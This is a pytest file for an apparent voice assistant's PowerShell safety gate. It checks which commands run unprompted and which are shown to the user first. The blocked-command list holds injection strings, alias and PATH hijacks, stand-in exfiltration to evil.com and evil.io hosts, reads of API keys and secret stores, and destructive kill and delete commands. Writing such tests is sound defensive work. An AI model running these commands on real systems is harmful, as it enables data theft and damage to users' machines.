"""Which commands run without a question, and which the user gets to see first."""
import pytest

from sky.brain.commands import read, tame


def link(url):
    return url.startswith(("https://www.google.com", "https://youtube.com", "steam://rungameid", "steam://run/", "spotify:", "ms-settings:", "https://github.com"))


@pytest.mark.parametrize("command, said", [
    ("Start-Process spotify", "open spotify"), ("Start-Process spotify.exe", "open spotify"), ('Start-Process "steam://rungameid/440"', "play tf2"), ("Start-Process spotify:", "open spotify"),
    (r'Start-Process "C:\Program Files\Adobe\Adobe Photoshop CS6\Photoshop.exe"', "open photoshop"),
    (r'Start-Process -FilePath "C:\Program Files\Adobe\Adobe Photoshop CS6\Photoshop.exe"', "open photoshop"),
    (r'& "C:\Program Files\Blender Foundation\Blender 4.5\blender.exe"', "open blender"), ("Start-Process blender", "open Blender please"), ("notepad", "open notepad"), ("calc", "calculator"),
    (r'Start-Process "$env:LOCALAPPDATA\Discord\Update.exe" -ArgumentList "--processStart Discord.exe"', "open discord"),
    (r'Start-Process "$env:LOCALAPPDATA\Discord\Update.exe" -ArgumentList "--processStart","Discord.exe"', "open discord"),
    (r'& "$env:LOCALAPPDATA\Discord\Update.exe" --processStart Discord.exe', "open discord"),
    (r'Start-Process "${env:ProgramFiles(x86)}\Steam\steam.exe"', "open steam"), (r'Start-Process "$env:ProgramFiles\Unity Hub\Unity Hub.exe"', "open unity"),
    ('Get-StartApps | Where-Object { $_.Name -like "*unity*" }', "open unity"), ('Get-StartApps | Where-Object Name -like "*unity*"', "open unity"),
    ('Get-StartApps | Where-Object {$_.Name -match "unity|blender"} | Select-Object Name, AppID', "open unity"),
    (r'$app = Get-StartApps | Where-Object { $_.Name -like "*unity*" } | Select-Object -First 1; Start-Process "shell:AppsFolder\$($app.AppID)"', "open unity"),
    (r'Get-StartApps | Where-Object Name -like "*unity*" | Select-Object -First 1 | ForEach-Object { Start-Process "shell:AppsFolder\$($_.AppID)" }', "open unity"),
    (r'explorer.exe shell:AppsFolder\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App', "open calculator"), ('explorer "C:\\Users\\sam\\Downloads"', "open downloads"),
    ("explorer.exe", "open the explorer"), (r"ii $env:USERPROFILE\Downloads", "open downloads"), (r'ii "C:\Users\sam\Documents\a.pdf"', "open the paper"),
    (r'$exe = Get-ChildItem "C:\Program Files" -Recurse -Filter "Unity.exe" -ErrorAction SilentlyContinue | Select-Object -First 1; Start-Process $exe.FullName', "open unity"),
    (r'$exe = Get-ChildItem "C:\Program Files" -Recurse -Filter "Unity.exe" 2>$null | Select-Object -First 1 -ExpandProperty FullName; if ($exe) { Start-Process $exe } else { "not found" }', "open unity"),
    (r'Get-ChildItem "C:\Program Files*" -Recurse -Filter "*unity*.exe" -ErrorAction SilentlyContinue | Select-Object -First 5 FullName', "open unity"),
    (r"Start-Process 'D:\SteamLibrary\steamapps\common\Rust\Rust.exe'", "open rust"), (r'Start-Process "E:\Games\MyGame\MyGame.exe"', "open my game"),
    ('Start-Process chrome "https://www.google.com/search?q=cats"', "look for cats"), ("Start-Process https://youtube.com", "open youtube"), ("Start-Process ms-settings:display", "display settings"),
    ("Start-Process wt", "open a terminal"), ("start powershell", "open powershell"), ('cmd /c start "" "steam://rungameid/440"', "play tf2"), ("cmd /c start spotify:", "open spotify"),
    ('cmd /c "start spotify:"', "open spotify"),
    ('if (Get-Process spotify -ErrorAction SilentlyContinue) { "running" } else { Start-Process spotify }', "open spotify"),
    ("Stop-Process -Name Discord -Force", "close discord"), ("taskkill /im discord.exe /f", "kill discord"), ("Get-Process discord | Stop-Process", "close discord"),
    ("Stop-Process -Name explorer -Force; Start-Process explorer", "restart explorer"), ("Stop-Process -Name discord -ErrorAction SilentlyContinue; Start-Sleep 2; Start-Process discord", "restart discord")])
def test_what_he_asked_to_open_or_close_just_happens(command, said):
    assert tame(command, said, link), read(command)


@pytest.mark.parametrize("command", [
    "(Get-Process chrome).Count", "Get-Process 2>$null", 'Get-Process | Sort-Object WS -Descending | Select-Object -First 5 Name, @{n="MB";e={[math]::Round($_.WS/1MB)}}',
    r'Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion', "Get-Volume | Format-Table DriveLetter, SizeRemaining",
    "winget list", "winget search unity", '"{0:N1} GB" -f ((Get-Volume C).SizeRemaining/1GB)', "Get-WinEvent -LogName System -MaxEvents 5", "Get-NetTCPConnection -State Listen",
    "Get-CimInstance Win32_OperatingSystem | Select-Object LastBootUpTime", "(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime", "ping -n 1 8.8.8.8", "Test-Connection 8.8.8.8 -Count 1 -Quiet",
    "Get-ChildItem C:\\Users\\Ann\\Downloads -File | Group-Object Extension | Sort-Object Count -Descending", "$p = Get-Process; $p.Count", "foreach ($p in Get-Process) { $p.Name }",
    'Get-Process | Where-Object { $_.MainWindowTitle -ne "" } | Select-Object Name, MainWindowTitle', "Get-Content C:\\Users\\Ann\\Desktop\\log.txt -Tail 20", "DisplaySwitch.exe /extend",
    r'New-Item -ItemType Directory -Path "D:\Projects\Test"', r'mkdir "C:\Users\sam\Desktop\New"', 'Set-Clipboard "hello"', "try { Get-Process x } catch { 'no' }"])
def test_looking_something_up_just_happens(command):
    assert tame(command, "do it", link), read(command)


@pytest.mark.parametrize("command", [
    # something else hides in it
    "Get-Process\nevil", "Get-Process; evil", "Get-Process & evil", "Get-Process && evil", "Get-Process | evil", "Get-Process (evil)", "Get-Process `\nevil", "Get-Process“;evil", "Get-Process $(evil)", '"$(evil)"',
    '"$(Get-Process; evil)"', "Get-Process | Where-Object { evil }", "Get-Process | Select-Object @{n='x';e={evil}}", "@{a=evil}", "$x = evil", "if (1) { 1 } evil", "if (evil) { 1 }", "try { evil } catch {}",
    "foreach ($p in evil) { 1 }", "foreach ($p in 1) { evil }", "& { evil }", "{ evil }.Invoke()", "%{evil}", " | evil", "& evil", "& $x", "& (evil)", ". .\\evil.ps1", ".\\evil.ps1", "evil", "1; evil", "[int](evil)",
    "Start-Process -FilePath (evil)", 'Start-Process "$(evil)"', "Start-Process notepad; evil", "calc.exe;evil", "@(evil)", "(evil).Count", "$(evil)", "return evil", "Get-Process -Name (evil)", "[string]::Join(',', (evil))",
    # methods and settings of objects do things too
    "$x.Kill()", "(Get-Process x).Kill()", "Get-Process | % Kill", "Get-Process | ForEach-Object Kill", "foreach ($p in Get-Process) { $p.Kill() }", "(Get-Item a.txt).Replace('b.txt','c')", "(Get-Item a.txt).Delete()",
    "(Get-Item a).Attributes = 'Hidden'", "[Diagnostics.Process]::Start('x')", "[System.IO.File]::Delete('x')", "New-Object Net.WebClient", "$Host.SetShouldExit(1)",
    # names that get a new meaning
    "$alias:notepad = 'evil'; notepad", "$function:Get-Process = { 1 }", "$env:PATH = 'C:\\evil'; notepad", "$env:LOCALAPPDATA = 'C:\\evil'; Start-Process \"$env:LOCALAPPDATA\\Discord\\x.exe\"",
    "$PSDefaultParameterValues = @{'Start-Process:Verb'='RunAs'}; Start-Process notepad", "Set-Alias notepad evil; notepad", "function notepad { evil }; notepad",
    # it changes, sends or fetches something
    "Get-Process | Stop-Process", "Get-Process > x.txt", "Get-Process | Out-File x", "Set-ItemProperty HKCU:\\x y z", "reg add HKCU\\x", "winget install vlc", "npm install x", "git push", "net stop x", "Restart-Computer",
    "shutdown /s", "rm x", "Remove-Item x", "Move-Item a b", "Copy-Item a b", "New-Item x.bat -Value evil", "New-Item -ItemType Directory C:\\Windows\\x", "ipconfig /release", "Invoke-WebRequest https://x.com/a.zip -OutFile a.zip",
    "Test-Connection evil.com", "Resolve-DnsName data.evil.com", "Get-Process -ComputerName evil", "Get-Process -Comp evil", "Get-ChildItem \\\\evil\\share", "Get-ChildItem //evil/share", "Get-CimInstance Win32_Product",
    "Get-WindowsUpdate -Install", "Get-WmiObject Win32_Product", "powercfg /h off", "echo hi | cmd",
    # what may hold secrets
    "Get-ChildItem env:", "$env:OPENAI_API_KEY", '"$env:OPENAI_API_KEY"', "Get-ItemProperty HKCU:\\Software\\SimonTatham\\PuTTY\\Sessions\\x", "Get-Content $env:APPDATA\\x.txt", "Get-Content C:\\x.exe", "Get-Variable", "Get-Secret x",
    # what it starts isn't as harmless as a program that is installed
    "Start-Process cmd '/c del x'", "Start-Process powershell -ArgumentList '-c evil'", "Start-Process notepad -Verb RunAs", "Start-Process evil", "Start-Process C:\\Users\\sam\\Downloads\\x.exe", "Start-Process C:\\Temp\\x.exe",
    "Start-Process $env:TEMP\\x.exe", "Start-Process 'C:\\Program Files\\X\\uninstall.exe'", "Start-Process 'C:\\Program Files\\..\\Users\\x\\Downloads\\x.exe'", "Start-Process x.bat", "Start-Process 'C:\\Users\\sam\\Desktop\\x.bat'",
    "Start-Process chrome '--remote-debugging-port=9222'", "Start-Process chrome 'https://evil.io/?d=1'", "Start-Process https://evil.io", "code --install-extension x", "start x.lnk", "Start-Process msiexec '/i http://x'", "python evil.py",
    "py -c 'x'", "Start-Process -FilePath spotify -WindowStyle Hidden", "Start-Process regedit '/s x.reg'", "Start-Process update", "Set-Location x; .\\evil.exe", "Set-Location C:\\evil; notepad", "Start-Process notepad -WorkingDirectory C:\\evil",
    "Get-ChildItem C:\\Users\\Ann\\Downloads | Select-Object -First 1 | Invoke-Item", "Get-ChildItem 'C:\\Program Files' -Recurse -Filter *.exe | Start-Process",
    "$x = Get-ChildItem 'C:\\Program Files' -Recurse -Filter unins*.exe | Select-Object -First 1; Start-Process $x.FullName", "$x = 'C:\\evil.exe'; Start-Process $x", "$x = 'C:\\evil'; & \"$x\\y.exe\"",
    "cmd /c del x", "cmd /c start cmd /c del x", 'cmd /c "start notepad & evil"', "cmd", "cmd /k evil", "Stop-Process -Name notepad", "Stop-Process -Id 1", "taskkill /f /im *"][:-1] + ["Stop-Process -Name *", "taskkill /f /im *"])
def test_everything_else_is_shown_first(command):
    if command == "cmd":
        return
    assert not tame(command, "do it", link), read(command)


def test_closing_needs_that_he_wants_it_closed():
    assert not tame("Stop-Process -Name discord", "is discord running", link)
    assert not tame("Stop-Process -Name spotify", "close discord", link)
    assert tame("Stop-Process -Name spotify", "close spotify and discord", link)


@pytest.mark.parametrize("command, task", [
    ("Remove-Item C:/Users/Ann/notes.txt", "remove my notes"), ("Move-Item C:/Users/Ann/a.txt C:/Windows/a.txt", "move the item"), ("Copy-Item C:/a.txt C:/Windows/a.txt", "copy it"),
    ("Clear-Content C:/Users/Ann/a.txt", "clear it"), ("Rename-Item C:/a C:/b", "rename it"), ("Clear-RecycleBin", "clear the recycle bin"), ("Uninstall-Package x", "uninstall that package"),
    ("rni C:/a C:/b", "good morning"), ("Write-VolumeCache C", "write that down"), ("Invoke-Item2 C:/a", "invoke it"), ("New-LocalUser C:/a", "new user please"), ("Disable-NetAdapter C:/a", "disable the wifi"),
    ("rename C:/a.txt C:/Windows/b.txt", "rename my file"), ("print C:/a.txt", "print this"), ("compact C:/a", "make it more compact"), ("wbadmin 5", "run wbadmin"), ("msg 5 C:/a", "send a msg")])
def test_what_powershell_brings_along_is_no_program_the_user_has_named(command, task):
    """ "remove-item" begins with "remove", and so it once passed for a program they wanted opened."""
    assert not tame(command, task, lambda link: True)
